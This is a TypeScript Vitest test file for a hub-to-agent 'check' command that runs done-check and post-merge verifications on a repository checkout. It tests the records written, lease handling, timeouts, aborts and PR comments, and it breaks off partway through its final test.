// docketship#2260 (reqts/hub-automation.md, story 8): the `check` agent-link command. The hub sends it to the machine that holds the repo checkout; the agent runs the
// repo's own done-check at the commit and replies with the result; the hub writes the bridge's automation records. The agent is the real one from packages/agent over the real
// link, with an injected check runner and checkout lookup. A raw WebSocket stands in for a hub or an old agent where the test needs a message the real hub never sends.
// No test spawns `gh`, `git` or reaches T3.
import type { Server } from 'node:http'
import { WebSocket, WebSocketServer } from 'ws'
import { afterAll, describe, expect, it } from 'vitest'
import { AgentLinkMessageSchema, CheckSchema, HubToAgentSchema, ReplySchema } from '@docketship/contracts'
import { createAgent, createT3Commands, createT3ThreadReader, createWsSocketFactory, type Agent, type CheckRuns } from '../../../packages/agent/src/index.js'
import { createAgentCheck, createAgentLink, createAutomationWriter, createHubApp, createMemoryThreadStore, type AgentCheckDeps, type AgentLink } from '../../../packages/hub/src/index.ts'
import { createMemoryStateStore } from '../../../src/state/memory-state-store.js'
import type { DoneCheckRun } from '../../../src/done-check/done-check.js'
import { verifyClaimKey } from '../../../packages/hub/src/agent-check.ts'
import { buildLacksWith } from '../../../packages/hub/src/build-lacks.ts'
import { postMergeAttemptCounter } from '../../../src/github-writes/post-merge.js'
import type { AutomationRecord } from '../../../src/core/model.js'
import { createCheckRuns } from '../../../packages/agent/src/check-runs.js'
import { createFixture, fakeClient } from '../agent/agent-fixture.js'
import { listenHub } from '../../helpers/hub-listen.js'

const TOKEN = 'test-token'
const NOW = new Date('2026-11-06T12:00:00.000Z')
const REPO = 'acme/app'
const HEAD = 'a'.repeat(40)
const MERGE = 'b'.repeat(40)
const SUBJECT = 'pr:acme/app#7'

const servers: Server[] = []
const stops: Array<() => void> = []
const links: AgentLink[] = []
const sockets: WebSocket[] = []
afterAll(async () => {
  for (const stop of stops) stop()
  for (const socket of sockets) socket.terminate()
  for (const link of links) link.close()
  await Promise.all(servers.map((server) => new Promise<void>((resolve) => server.close(() => resolve()))))
})

async function startHub(): Promise<{ link: AgentLink; port: number; store: ReturnType<typeof createMemoryStateStore> }> {
  const link = createAgentLink({ store: createMemoryThreadStore(), timeoutMs: 5000, log: () => {}, newId: (() => { let n = 0; return () => `req-${++n}` })() })
  links.push(link)
  const { server, port } = await listenHub(createHubApp({ token: TOKEN, version: '1', link }))
  servers.push(server)
  return { link, port, store: createMemoryStateStore() }
}

const run = (code: number, sha: string): DoneCheckRun => ({ code, outcome: { sha, results: [], nodeNote: 'node 24', comment: `comment at ${sha}`, closingIssueNumbers: [7] } })
interface Ran { check: string; repo: string; pr: number; sha: string; repoDir: string }

async function startRealAgent(port: number, checks: CheckRuns | undefined, extra: { checkLimitMs?: number } = {}): Promise<Agent> {
  const { client } = fakeClient()
  const fx = createFixture()
  const agent = createAgent({
    hubUrl: `ws://127.0.0.1:${port}/agent-link`, machineId: 'beta', agentVersion: '0', t3EnvironmentId: null, bootId: 'boot-1',
    reader: createT3ThreadReader({ dbPath: fx.dbPath, now: () => NOW, warn: () => {} }),
    commands: createT3Commands({ client, newId: () => 'id', openThread: async () => {}, environmentId: () => null, ...(checks === undefined ? {} : { checks }), ...(extra.checkLimitMs === undefined ? {} : { checkLimitMs: extra.checkLimitMs }) }),
    createSocket: createWsSocketFactory(TOKEN), timers: { setTimeout: (fn, ms) => setTimeout(fn, ms), clearTimeout: (handle) => clearTimeout(handle) }, log: () => {}, pollIntervalMs: 0, reconnect: { baseMs: 20, maxMs: 50 },
  })
  stops.push(() => agent.stop())
  agent.start()
  return agent
}

type Store = ReturnType<typeof createMemoryStateStore>
let ids = 0
/** The hub's sender over the real link. `claims` is the bridges' shared store, where the verify lease lives. */
function senderOn(hub: { link: AgentLink; store: Store }, extra: { timeoutMs?: number; now?: () => Date; commitStatuses?: AgentCheckDeps['commitStatuses']; warn?: (line: string) => void; buildId?: string } = {}) {
  ids = 0
  return createAgentCheck({
    link: hub.link, automation: createAutomationWriter(hub.store), claims: hub.store, newId: () => `cmd-${++ids}`, now: extra.now ?? (() => NOW),
    every: () => () => undefined, ...(extra.timeoutMs === undefined ? {} : { timeoutMs: extra.timeoutMs }),
    ...(extra.commitStatuses === undefined ? {} : { commitStatuses: extra.commitStatuses }), ...(extra.warn === undefined ? {} : { warn: extra.warn }),
    ...(extra.buildId === undefined ? {} : { buildId: extra.buildId }),
  })
}

interface RawAgent { inbox: Array<Record<string, unknown>>; socket: WebSocket }
/** A WebSocket that speaks the agent side by hand: the old agent (`kinds` absent) or a new one that answers a check as `onCheck` says. */
async function rawAgent(port: number, opts: { kinds?: string[]; onCheck?: (message: Record<string, unknown>, socket: WebSocket) => void } = {}): Promise<RawAgent> {
  const socket = new WebSocket(`ws://127.0.0.1:${port}/agent-link`, { headers: { Authorization: `Bearer ${TOKEN}` } })
  sockets.push(socket)
  await new Promise((resolve) => socket.once('open', resolve))
  const inbox: Array<Record<string, unknown>> = []
  socket.on('message', (data) => {
    const message = JSON.parse(String(data)) as Record<string, unknown>
    inbox.push(message)
    if (message.kind === 'check') opts.onCheck?.(message, socket)
  })
  socket.send(JSON.stringify({ v: 1, kind: 'hello', machineId: 'beta', agentVersion: '0', t3EnvironmentId: null, bootId: `boot-${sockets.length}`, lastSeq: 0, ...(opts.kinds === undefined ? {} : { commandKinds: opts.kinds }) }))
  socket.send(JSON.stringify({ v: 1, kind: 'snapshot', seq: 1, reason: 'connect', threads: [] }))
  await new Promise((resolve) => setTimeout(resolve, 50))
  return { inbox, socket }
}

async function until<T>(read: () => T, done: (value: T) => boolean): Promise<T> {
  const deadline = Date.now() + 5000
  for (;;) {
    const value = read()
    if (done(value)) return value
    if (Date.now() > deadline) throw new Error(`condition not met; last value ${JSON.stringify(value)}`)
    await new Promise((resolve) => setTimeout(resolve, 20))
  }
}

const recordsOf = async (store: Store): Promise<Array<{ threadId: string; rule: string; key: string; value: string | null; at: string }>> => {
  const all = await store.getAllRecords('automation')
  // The ids are `cmd-<n>`, issued in write order.
  return Object.entries(all).sort(([x], [y]) => x.localeCompare(y, undefined, { numeric: true })).map(([, r]) => r as { threadId: string; rule: string; key: string; value: string | null; at: string })
}

function rig(runner: (input: Ran, signal?: AbortSignal) => Promise<DoneCheckRun>, checkouts: Record<string, string> = { [REPO]: '/work/app' }) {
  const ran: Ran[] = []
  const lookups: Array<[string, string | undefined]> = []
  const checks: CheckRuns = { checkoutFor: (repo, project) => { lookups.push([repo, project]); return checkouts[project === undefined ? repo.toLowerCase() : `${repo.toLowerCase()}:${project}`] }, run: async (check, input, signal) => { ran.push({ check, ...input }); return runner({ check, ...input }, signal) } }
  return { ran, checks, lookups }
}


const AT = NOW.toISOString()
const input = { machineId: 'beta', subject: SUBJECT, repo: REPO, pr: 7 } as const
const ready = (hub: { link: AgentLink }) => until(() => hub.link.connected(), (m) => m.includes('beta'))

describe('docketship#2260: the check agent command', () => {
  // docketship#2559: the hub stops waiting at DONE_CHECK_LIMIT_MS but cannot reach the run on the agent; the agent's own limit aborts it.
  it('aborts a done-check run that passes the agent check limit, and replies that it did', async () => {
    const hub = await startHub()
    const signals: AbortSignal[] = []
    const { checks } = rig((_i, signal) => new Promise((_resolve, reject) => {
      if (signal === undefined) return
      signals.push(signal)
      signal.addEventListener('abort', () => reject(signal.reason))
    }))
    await startRealAgent(hub.port, checks, { checkLimitMs: 150 })
    await ready(hub)
    expect(signals).toHaveLength(0)
    await expect(senderOn(hub).run({ ...input, check: 'done-check', sha: HEAD })).rejects.toThrow(/limit/)
    expect(signals).toHaveLength(1)
    expect(signals[0]?.aborted).toBe(true)
  })

  // docketship#2855: the hub's limit fires before the agent's, so the hub names the run in a `check-abort` command and the agent ends it at once.
  it('aborts a done-check run on the hub\'s check-abort, writes no second failed record for it, and ignores an abort for a run that is not in flight', async () => {
    const hub = await startHub()
    const signals: AbortSignal[] = []
    const { checks } = rig((_i, signal) => new Promise((_resolve, reject) => {
      if (signal === undefined) return
      signals.push(signal)
      signal.addEventListener('abort', () => reject(signal.reason))
    }))
    await startRealAgent(hub.port, checks)
    await ready(hub)
    expect(hub.link.serves('beta', 'check-abort')).toBe(true)
    const sender = senderOn(hub)
    const full = { ...input, check: 'done-check', sha: HEAD } as const
    await sender.abort(full)
    const running = sender.run(full)
    const settled = expect(running).rejects.toThrow(/limit/)
    await until(() => signals.length, (n) => n === 1)
    expect(signals[0]?.aborted).toBe(false)
    await sender.abort(full)
    await settled
    expect(signals[0]?.aborted).toBe(true)
    // The hub's caller wrote `failed` when its limit fired; the aborted run's own reply wrote none.
    expect((await recordsOf(hub.store)).map((r) => r.value)).toEqual([null])
    await sender.abort(full)
  })

  it('runs done-check at the head sha on the agent and records the start the bridge records', async () => {
    const hub = await startHub()
    const { ran, checks } = rig(async (i) => run(0, i.sha))
    await startRealAgent(hub.port, checks)
    await ready(hub)
    const report = await senderOn(hub).run({ ...input, check: 'done-check', sha: HEAD })
    expect(ran).toEqual([{ check: 'done-check', repo: REPO, pr: 7, sha: HEAD, repoDir: '/work/app' }])
    expect(report).toMatchObject({ passed: true, code: 0, sha: HEAD, closingIssueNumbers: [7] })
    expect(await recordsOf(hub.store)).toEqual([
      { threadId: SUBJECT, rule: 'done-check', key: HEAD, value: null, at: AT, commandId: 'cmd-1' },
      { threadId: SUBJECT, rule: 'done-check-finished', key: HEAD, value: null, at: AT, commandId: 'cmd-2' },
    ])
  })

  it('docketship#3877: records a done-check that judged the body untrusted as untrusted body, and a post-merge one as none', async () => {
    const hub = await startHub()
    const { checks } = rig(async () => ({ code: 1, outcome: null, noItems: true, untrusted: true }))
    await startRealAgent(hub.port, checks)
    await ready(hub)
    const sender = senderOn(hub)
    expect(await sender.run({ ...input, check: 'done-check', sha: HEAD })).toMatchObject({ passed: false, untrusted: true })
    await sender.run({ ...input, check: 'post-merge', sha: MERGE })
    const records = await recordsOf(hub.store)
    expect(records.map((r) => [r.rule, r.key, r.value])).toEqual([
      ['done-check', HEAD, null],
      ['done-check', HEAD, 'untrusted body'],
      ['post-merge', MERGE, null],
      ['post-merge', MERGE, 'none'],
    ])
  })

  it('docketship#4331: stamps the untrusted body record with the build the hub runs, so a later build can tell its own refusal from an older one', async () => {
    const hub = await startHub()
    const { checks } = rig(async () => ({ code: 1, outcome: null, noItems: true, untrusted: true }))
    await startRealAgent(hub.port, checks)
    await ready(hub)
    const sender = senderOn(hub, { buildId: 'build-b' })
    await sender.run({ ...input, check: 'done-check', sha: HEAD })
    const records = await recordsOf(hub.store)
    expect(records.map((r) => [r.rule, r.key, r.value])).toEqual([
      ['done-check', HEAD, null],
      ['done-check', HEAD, 'untrusted body@build-b'],
    ])
  })

  it('records a red done-check as finished and a post-merge pass as ok, keeping the verify lease as done', async () => {
    const hub = await startHub()
    const { checks } = rig(async (i) => run(i.check === 'done-check' ? 1 : 0, i.sha))
    await startRealAgent(hub.port, checks)
    await ready(hub)
    const sender = senderOn(hub)
    expect((await sender.run({ ...input, check: 'done-check', sha: HEAD })).passed).toBe(false)
    const merged = await sender.run({ ...input, check: 'post-merge', sha: MERGE })
    expect(merged).toMatchObject({ passed: true, comment: `comment at ${MERGE}` })
    const records = await recordsOf(hub.store)
    expect(records.map((r) => [r.threadId, r.rule, r.key, r.value, r.at])).toEqual([
      [SUBJECT, 'done-check', HEAD, null, AT],
      [SUBJECT, 'done-check-finished', HEAD, null, AT],
      [SUBJECT, 'post-merge', MERGE, null, AT],
      [SUBJECT, 'post-merge', MERGE, 'ok', AT],
    ])
    expect(await hub.store.get(verifyClaimKey(REPO, 7, MERGE))).toMatchObject({ done: true })
  })

  it('docketship#4702: records a done-check that found no cmd: or journey: item, and so posted no status, as finished', async () => {
    const hub = await startHub()
    const { checks } = rig(async () => ({ code: 1, outcome: null, noItems: true }))
    await startRealAgent(hub.port, checks)
    await ready(hub)
    expect(await senderOn(hub).run({ ...input, check: 'done-check', sha: HEAD })).toMatchObject({ passed: false, noItems: true })
    // The `done-check` records keep their meaning (the newest one is still the start record, which the body-edit reruns read); the finish is a record of its own.
    expect((await recordsOf(hub.store)).map((r) => [r.rule, r.key, r.value])).toEqual([['done-check', HEAD, null], ['done-check-finished', HEAD, null]])
  })

  it('records none for a post-merge with no items, keeping the lease as done (#2352)', async () => {
    const hub = await startHub()
    const { checks } = rig(async () => ({ code: 1, outcome: null, noItems: true }))
    await startRealAgent(hub.port, checks)
    await ready(hub)
    const report = await senderOn(hub).run({ ...input, check: 'post-merge', sha: MERGE })
    expect(report).toMatchObject({ passed: false, noItems: true })
    expect((await recordsOf(hub.store)).map((r) => r.value)).toEqual([null, 'none'])
    expect(await hub.store.get(verifyClaimKey(REPO, 7, MERGE))).toMatchObject({ done: true })
  })

  it('records waiting, not failed, for a post-merge that waits on the deploy, and frees the lease for the next run (#4415)', async () => {
    const hub = await startHub()
    const { checks } = rig(async (i) => ({ ...run(1, i.sha), awaitsDeploy: true }))
    await startRealAgent(hub.port, checks)
    await ready(hub)
    const report = await senderOn(hub).run({ ...input, check: 'post-merge', sha: MERGE })
    expect(report).toMatchObject({ passed: false, awaitsDeploy: true })
    expect((await recordsOf(hub.store)).map((r) => r.value)).toEqual([null, 'waiting'])
    expect(await hub.store.get(verifyClaimKey(REPO, 7, MERGE))).toBeUndefined()
  })

  // docketship#4643: a red run whose red items are all `post-deploy` waits while the running hub build lacks the merge sha; the updater has not deployed it yet.
  it.each<[string, boolean, boolean, string]>([
    ['records waiting, not failed, when only post-deploy items are red and the hub build lacks the merge sha', true, true, 'waiting'],
    ['records failed when only post-deploy items are red and the hub build holds the merge sha', true, false, 'failed'],
    ['records failed when an item with no post-deploy mark is red, whatever the hub build holds', false, true, 'failed'],
  ])('%s (#4643)', async (_why, postDeployOnly, lacks, value) => {
    const hub = await startHub()
    const { checks } = rig(async (i) => ({ ...run(1, i.sha), ...(postDeployOnly ? { postDeployOnly: true as const } : {}) }))
    await startRealAgent(hub.port, checks)
    await ready(hub)
    const asked: Array<[string, string]> = []
    ids = 0
    const sender = createAgentCheck({
      link: hub.link, automation: createAutomationWriter(hub.store), claims: hub.store, newId: () => `cmd-${++ids}`, now: () => NOW, every: () => () => undefined,
      buildLacks: async (repo, sha) => { asked.push([repo, sha]); return lacks },
    })
    await sender.run({ ...input, check: 'post-merge', sha: MERGE })
    expect((await recordsOf(hub.store)).map((r) => r.value)).toEqual([null, value])
    expect(await hub.store.get(verifyClaimKey(REPO, 7, MERGE))).toBeUndefined()
    expect(asked).toEqual(postDeployOnly ? [[REPO, MERGE]] : [])
  })

  // docketship#4780: the same wait for a merge in another repo, read from that repo's GitHub deployments.
  it.each<[string, string, string, number]>([
    ['records waiting and counts no attempt while no successful deployment holds the merge', 'in_progress', 'waiting', 0],
    ['records failed once a successful deployment holds the merge', 'success', 'failed', 1],
  ])('another repo: %s (#4780)', async (_why, state, value, attempts) => {
    const hub = await startHub()
    const { checks } = rig(async (i) => ({ ...run(1, i.sha), postDeployOnly: true as const }))
    await startRealAgent(hub.port, checks)
    await ready(hub)
    ids = 0
    const gh = {
      run: async (args: readonly string[]) => {
        const path = args[1] ?? ''
        const stdout = path.endsWith('/deployments?per_page=100') ? JSON.stringify([{ id: 1, sha: MERGE, created_at: '2026-11-28T22:30:00Z' }])
          : path.endsWith('/statuses?per_page=100') ? JSON.stringify([{ state }])
          : '2026-11-28T22:12:10Z'
        return { stdout, stderr: '', code: 0 }
      },
    }
    const sender = createAgentCheck({
      link: hub.link, automation: createAutomationWriter(hub.store), claims: hub.store, newId: () => `cmd-${++ids}`, now: () => NOW, every: () => () => undefined,
      buildLacks: buildLacksWith(gh, 'abc1234', () => 'docketship/docketship'),
    })
    expect(REPO).not.toBe('docketship/docketship')
    await sender.run({ ...input, check: 'post-merge', sha: MERGE })
    const records = await recordsOf(hub.store)
    expect(records.map((r) => r.value)).toEqual([null, value])
    expect(postMergeAttemptCounter(records as AutomationRecord[])({ subject: SUBJECT, repo: REPO, pr: 7, mergeSha: MERGE, repoDir: '/r' })).toBe(attempts)
  })

  // docketship#4797: another attempt cannot set the variable, so such a run is neither a failed attempt nor one to send again.
  const UNSET_ITEMS = [{ item: '`cmd:` post-deploy `psql "$DATABASE_URL"` exits 0', reason: "the command reads $DATABASE_URL, which is not set in the done-check runner's environment" }]
  it.each<[string, boolean, Array<[string | null, unknown]>]>([
    ['records unset-variable with the items on a deployed merge', false, [[null, undefined], ['unset-variable', UNSET_ITEMS]]],
    ['records waiting while the merge is not deployed', true, [[null, undefined], ['waiting', undefined]]],
  ])('a run whose red items all read an unset variable: %s (#4797)', async (_why, lacks, expected) => {
    const hub = await startHub()
    const { checks } = rig(async (i) => ({ ...run(1, i.sha), postDeployOnly: true as const, unsetVariableItems: UNSET_ITEMS }))
    await startRealAgent(hub.port, checks)
    await ready(hub)
    ids = 0
    const sender = createAgentCheck({
      link: hub.link, automation: createAutomationWriter(hub.store), claims: hub.store, newId: () => `cmd-${++ids}`, now: () => NOW, every: () => () => undefined,
      buildLacks: async () => lacks,
    })
    await sender.run({ ...input, check: 'post-merge', sha: MERGE })
    const records = (await recordsOf(hub.store)) as Array<{ value: string | null; unsetVariableItems?: unknown }>
    expect(records.map((r) => [r.value, r.unsetVariableItems])).toEqual(expected)
    expect(await hub.store.get(verifyClaimKey(REPO, 7, MERGE))).toBeUndefined()
  })

  it('records failed for a post-deploy-only red run when the build probe throws (#4643)', async () => {
    const hub = await startHub()
    const { checks } = rig(async (i) => ({ ...run(1, i.sha), postDeployOnly: true as const }))
    await startRealAgent(hub.port, checks)
    await ready(hub)
    ids = 0
    const sender = createAgentCheck({
      link: hub.link, automation: createAutomationWriter(hub.store), claims: hub.store, newId: () => `cmd-${++ids}`, now: () => NOW, every: () => () => undefined,
      buildLacks: async () => { throw new Error('GitHub is down') },
    })
    await sender.run({ ...input, check: 'post-merge', sha: MERGE })
    expect((await recordsOf(hub.store)).map((r) => r.value)).toEqual([null, 'failed'])
  })

  // docketship#4840: the agent runs post-merge with no comment of its own and sends the text in its reply.
  async function commentRig(runner: (i: Ran) => Promise<DoneCheckRun>, extra: { failFirstPost?: boolean } = {}) {
    const hub = await startHub()
    const { checks } = rig(runner)
    await startRealAgent(hub.port, checks)
    await ready(hub)
    const posted: Array<[string, number, string]> = []
    const warnings: string[] = []
    let posts = 0
    ids = 0
    const sender = createAgentCheck({
      link: hub.link, automation: createAutomationWriter(hub.store), claims: hub.store, newId: () => `cmd-${++ids}`, now: () => NOW, every: () => () => undefined, warn: (line) => warnings.push(line),
      commentOnPr: async (repo, pr, body) => {
        posts += 1
        if (extra.failFirstPost === true && posts === 1) throw new Error('GitHub is down')
        posted.push([repo, pr, body])
      },
    })
    return { hub, sender, posted, warnings }
  }

  it('posts a post-merge reply\'s comment on the merged PR, once for each run, and posts nothing for a done-check (#4840)', async () => {
    const r = await commentRig(async (i) => run(1, i.sha))
    await r.sender.run({ ...input, check: 'done-check', sha: HEAD })
    expect(r.posted).toEqual([])
    await r.sender.run({ ...input, check: 'post-merge', sha: MERGE })
    expect(r.posted).toEqual([[REPO, 7, `comment at ${MERGE}`]])
    await r.sender.run({ ...input, check: 'post-merge', sha: MERGE })
    expect(r.posted).toHaveLength(2)
  })

  it('posts an unset-variable run\'s comment on the merged PR, after a waiting run of the same sha posted its own (#4797, #4840)', async () => {
    let calls = 0
    const r = await commentRig(async (i) => {
      calls += 1
      return { code: 1, ...(calls === 1 ? { awaitsDeploy: true } : { unsetVariableItems: UNSET_ITEMS }), outcome: { sha: i.sha, results: [], nodeNote: 'node 24', comment: `run ${calls}`, closingIssueNumbers: [7] } }
    })
    for (let n = 0; n < 2; n += 1) await r.sender.run({ ...input, check: 'post-merge', sha: MERGE })
    expect((await recordsOf(r.hub.store)).map((record) => record.value)).toEqual([null, 'waiting', null, 'unset-variable'])
    expect(r.posted.map(([, , body]) => body)).toEqual(['run 1', 'run 2'])
  })

  it('posts one comment for a merge sha\'s waiting runs, and the comment of the run that ends the wait (#4840)', async () => {
    let calls = 0
    const r = await commentRig(async (i) => {
      calls += 1
      return { code: calls < 3 ? 1 : 0, ...(calls < 3 ? { awaitsDeploy: true } : {}), outcome: { sha: i.sha, results: [], nodeNote: 'node 24', comment: `run ${calls}`, closingIssueNumbers: [7] } }
    })
    for (let n = 0; n < 3; n += 1) await r.sender.run({ ...input, check: 'post-merge', sha: MERGE })
    expect(r.posted.map(([, , body]) => body)).toEqual(['run 1', 'run 3'])
  })

  it('keeps the run\'s record and warns when the comment is not posted, and a later waiting run posts it (#4840)', async () => {
    const r = await commentRig(async (i) => ({ ...run(1, i.sha), awaitsDeploy: true }), { failFirstPost: true })
    await expect(r.sender.run({ ...input, check: 'post-merge', sha: MERGE })).resolves.toMatchObject({ awaitsDeploy: true })
    expect((await recordsOf(r.hub.store)).map((record) => record.value)).toEqual([null, 'waiting'])
    expect(r.warnings).toEqual([`hub check: post-merge ${REPO}#7: the run's comment was not posted: GitHub is down`])
    await r.sender.run({ ...input, check: 'post-merge', sha: MERGE })
    await r.sender.run({ ...input, check: 'post-merge', sha: MERGE })
    expect(r.posted).toEqual([[REPO, 7, `comment at ${MERGE}`]])
  })

  it('records a failed post-merge when the run is red or throws, and frees the lease for the retry', async () => {
    const hub = await startHub()
    let calls = 0
    const { checks } = rig(async () => { calls += 1; if (calls === 2) throw new Error('disk full'); return run(1, MERGE) })
    await startRealAgent(hub.port, checks)
    await ready(hub)
    const sender = senderOn(hub)
    expect((await sender.run({ ...input, check: 'post-merge', sha: MERGE })).passed).toBe(false)
    expect(await hub.store.get(verifyClaimKey(REPO, 7, MERGE))).toBeUndefined()
    await expect(sender.run({ ...input, check: 'post-merge', sha: MERGE })).rejects.toThrow(/disk full/)
    expect((await recordsOf(hub.store)).map((r) => r.value)).toEqual([null, 'failed', null, 'failed'])
    expect(await hub.store.get(verifyClaimKey(REPO, 7, MERGE))).toBeUndefined()
  })

  it('a dropped reply writes no failed and keeps the lease, so a second run cannot overlap the first', async () => {
    const hub = await startHub()
    await rawAgent(hub.port, { kinds: ['check'], onCheck: (_m, socket) => socket.terminate() })
    await ready(hub)
    const sender = senderOn(hub)
    await expect(sender.run({ ...input, check: 'post-merge', sha: MERGE })).rejects.toThrow()
    expect((await recordsOf(hub.store)).map((r) => r.value)).toEqual([null])
    expect(await hub.store.get(verifyClaimKey(REPO, 7, MERGE))).toBeDefined()
    // The agent is back and the lease is still held: the hub sends nothing and writes nothing.
    const again = await rawAgent(hub.port, { kinds: ['check'] })
    await ready(hub)
    await expect(sender.run({ ...input, check: 'post-merge', sha: MERGE })).rejects.toThrow(/held|running|done/)
    expect(again.inbox.filter((m) => m.kind === 'check')).toEqual([])
    expect((await recordsOf(hub.store)).map((r) => r.value)).toEqual([null])
  })

  it('a timeout writes no failed and keeps the lease', async () => {
    const hub = await startHub()
    const agent = await rawAgent(hub.port, { kinds: ['check'] })
    await ready(hub)
    const sender = senderOn(hub, { timeoutMs: 50 })
    await expect(sender.run({ ...input, check: 'post-merge', sha: MERGE })).rejects.toThrow(/did not reply/)
    expect(agent.inbox.filter((m) => m.kind === 'check')).toHaveLength(1)
    expect((await recordsOf(hub.store)).map((r) => r.value)).toEqual([null])
    expect(await hub.store.get(verifyClaimKey(REPO, 7, MERGE))).toBeDefined()
  })

  // docketship#4620: `done-check` posts the `docketship/done-when` status from the agent before its reply goes back, so a lost reply can leave a passed run with no record.
  const statusAt = (createdAt: string | null, state = 'success', context = 'docketship/done-when') => ({ context, state, description: '1 passed', targetUrl: null, createdAt, updatedAt: createdAt })
  const lost = {
    'a timeout': { onCheck: undefined, timeoutMs: 50, error: /did not reply/ },
    'a dropped connection': { onCheck: (_m: Record<string, unknown>, socket: WebSocket) => socket.terminate(), timeoutMs: 5000, error: /disconnected/ },
  }

  for (const [how, spec] of Object.entries(lost)) {
    it(`records ok for a post-merge whose reply is lost to ${how}, when the merge sha carries a success done-when status created after the start (#4620)`, async () => {
      const hub = await startHub()
      await rawAgent(hub.port, { kinds: ['check'], ...(spec.onCheck === undefined ? {} : { onCheck: spec.onCheck }) })
      await ready(hub)
      const reads: Array<[string, string]> = []
      // The start record carries milliseconds and GitHub's `created_at` does not: a status in the start's own second counts.
      const sender = senderOn(hub, { timeoutMs: spec.timeoutMs, now: () => new Date('2026-11-06T12:00:00.700Z'), commitStatuses: async (repo, sha) => { reads.push([repo, sha]); return [statusAt('2026-11-06T12:00:00Z')] } })
      const report = await sender.run({ ...input, check: 'post-merge', sha: MERGE })
      expect(report).toMatchObject({ passed: true, code: 0, sha: MERGE })
      expect(reads).toEqual([[REPO, MERGE]])
      expect((await recordsOf(hub.store)).map((r) => r.value)).toEqual([null, 'ok'])
      expect(await hub.store.get(verifyClaimKey(REPO, 7, MERGE))).toMatchObject({ done: true })
    })

    it(`keeps the lease and writes no failed for a post-merge lost to ${how} that no status proves (#4620)`, async () => {
      const unproven = [
        [],
        [statusAt('2026-11-06T11:59:59Z')],
        [statusAt('2026-11-06T12:00:05Z', 'failure')],
        [statusAt('2026-11-06T12:00:05Z', 'pending')],
        [statusAt('2026-11-06T12:00:05Z', 'success', 'ci/build')],
        [statusAt(null)],
      ]
      for (const statuses of unproven) {
        const hub = await startHub()
        await rawAgent(hub.port, { kinds: ['check'], ...(spec.onCheck === undefined ? {} : { onCheck: spec.onCheck }) })
        await ready(hub)
        const sender = senderOn(hub, { timeoutMs: spec.timeoutMs, commitStatuses: async () => statuses })
        await expect(sender.run({ ...input, check: 'post-merge', sha: MERGE }), JSON.stringify(statuses)).rejects.toThrow(spec.error)
        expect((await recordsOf(hub.store)).map((r) => r.value)).toEqual([null])
        const lease = await hub.store.get(verifyClaimKey(REPO, 7, MERGE))
        expect(lease).toBeDefined()
        expect(lease).not.toMatchObject({ done: true })
      }
    })
  }

  it('keeps the lost reply\'s own error and warns when the status read fails, and reads no status for a lost done-check (#4620)', async () => {
    const hub = await startHub()
    await rawAgent(hub.port, { kinds: ['check'] })
    await ready(hub)
    const warnings: string[] = []
    let reads = 0
    const sender = senderOn(hub, { timeoutMs: 50, warn: (line) => warnings.push(line), commitStatuses: async () => { reads += 1; throw new Error('gh: HTTP 502') } })
    await expect(sender.run({ ...input, check: 'post-merge', sha: MERGE })).rejects.toThrow(/did not reply/)
    expect(warnings.filter((line) => line.includes('HTTP 502'))).toHaveLength(1)
    await expect(sender.run({ ...input, check: 'done-check', sha: HEAD })).rejects.toThrow(/did not reply/)
    expect(reads).toBe(1)
    expect((await recordsOf(hub.store)).map((r) => r.value)).toEqual([null, null])
  })

  it('an old agent (no commandKinds in its hello, answers invalid) gets no command and costs no attempt', async () => {
    const hub = await startHub()
    const old = await rawAgent(hub.port, { onCheck: (m, socket) => socket.send(JSON.stringify({ v: 1, kind: 'reply', requestId: m.requestId, ok: false, error: { code: 'invalid', message: 'kind: Invalid discriminator value' } })) })
    await ready(hub)
    const sender = senderOn(hub)
    await expect(sender.run({ ...input, check: 'post-merge', sha: MERGE })).rejects.toThrow(/does not serve/)
    await expect(sender.run({ ...input, check: 'done-check', sha: HEAD })).rejects.toThrow(/does not serve/)
    expect(old.inbox.filter((m) => m.kind === 'check')).toEqual([])
    expect(await recordsOf(hub.store)).toEqual([])
    expect(await hub.store.get(verifyClaimKey(REPO, 7, MERGE))).toBeUndefined()
  })

  it('a new agent started with no check runner is not offered the command either', async () => {
    const hub = await startHub()
    await startRealAgent(hub.port, undefined)
    await ready(hub)
    await expect(senderOn(hub).run({ ...input, check: 'done-check', sha: HEAD })).rejects.toThrow(/does not serve/)
    expect(await recordsOf(hub.store)).toEqual([])
  })

  it('an agent that answers invalid, not-found or conflict ran nothing: no failed record, and the lease is freed', async () => {
    const hub = await startHub()
    const { checks } = rig(async () => run(0, MERGE), {})
    await startRealAgent(hub.port, checks)
    await ready(hub)
    await expect(senderOn(hub).run({ ...input, check: 'post-merge', repo: 'nobody/none', sha: MERGE })).rejects.toThrow(/checkout/)
    expect((await recordsOf(hub.store)).map((r) => r.value)).toEqual([null])
    expect(await hub.store.get(verifyClaimKey('nobody/none', 7, MERGE))).toBeUndefined()
  })

  it('a head that moved, or a merge commit other than the one named, answers conflict and writes no failed', async () => {
    const hub = await startHub()
    const other = 'c'.repeat(40)
    let mode: 'moved' | 'mismatch' = 'moved'
    const { checks } = rig(async () => (mode === 'moved' ? run(0, other) : { code: 1, outcome: null, shaMismatch: other }))
    await startRealAgent(hub.port, checks)
    await ready(hub)
    const sender = senderOn(hub)
    await expect(sender.run({ ...input, check: 'done-check', sha: HEAD })).rejects.toThrow(/moved/)
    mode = 'mismatch'
    await expect(sender.run({ ...input, check: 'post-merge', sha: MERGE })).rejects.toThrow(/moved|merge commit/)
    expect((await recordsOf(hub.store)).map((r) => r.value)).toEqual([null, null])
    expect(await hub.store.get(verifyClaimKey(REPO, 7, MERGE))).toBeUndefined()
  })

  it('names the story\'s project, so the agent resolves that checkout and not the first repo match', async () => {
    const hub = await startHub()
    const { ran, checks, lookups } = rig(async (i) => run(0, i.sha), { [REPO]: '/work/app', [`${REPO}:app-api`]: '/work/app-api' })
    await startRealAgent(hub.port, checks)
    await ready(hub)
    const sender = senderOn(hub)
    await sender.run({ ...input, check: 'done-check', sha: HEAD, project: 'app-api' })
    await sender.run({ ...input, check: 'done-check', sha: HEAD })
    expect(lookups).toEqual([[REPO, 'app-api'], [REPO, undefined]])
    expect(ran.map((r) => r.repoDir)).toEqual(['/work/app-api', '/work/app'])
  })

  it('cuts a long comment at a line, closes the open code fence and says it was cut', async () => {
    const hub = await startHub()
    const long = `docketship done-check\n\n  \`\`\`\n${'  line of output\n'.repeat(8000)}  \`\`\`\n`
    const { checks } = rig(async (i) => ({ code: 0, outcome: { sha: i.sha, results: [], nodeNote: 'n', comment: long, closingIssueNumbers: [] } }))
    await startRealAgent(hub.port, checks)
    await ready(hub)
